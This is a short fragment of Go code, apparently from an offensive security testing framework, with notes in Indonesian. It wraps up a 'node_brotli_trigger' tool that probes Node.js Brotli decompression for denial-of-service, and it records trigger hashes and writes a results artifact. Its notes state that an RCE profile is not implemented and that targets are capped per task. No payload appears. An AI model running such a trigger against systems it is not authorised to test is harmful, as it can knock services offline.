		"profil RCE upstream (Node v24.9.0 worker lab) TIDAK diimplementasikan; tool ini membuktikan dampak ketersediaan dan penolakan stream saja",
		fmt.Sprintf("cap keras %d target per task", nodeBrotliMaxTargets),
	}

	var artifacts []registry.ArtifactRef
	if in.Workdir != "" {
		p := filepath.Join(in.Workdir, "node_brotli_trigger.jsonl")
		if err := writeJSONL(p, results); err != nil {
			ev.Log("warn", "gagal menulis node_brotli_trigger.jsonl: "+err.Error())
		} else {
			artifacts = append(artifacts, exploitArtifactRef(in.Workdir, "node_brotli_trigger.jsonl", len(results)))
		}
	}

	return registry.Output{
		Summary: registry.SummarySpec{
			Tool: "node_brotli_trigger", Status: "ok",
			Counters: counters,
			Samples:  samples,
			Notes:    notes,
			Fields: map[string]any{
				"trigger_sha256": nodeBrotliTriggerSHA256,
				"trigger_bytes":  len(first) - 3,
			},
		},
		Artifacts: artifacts,
	}, nil
}
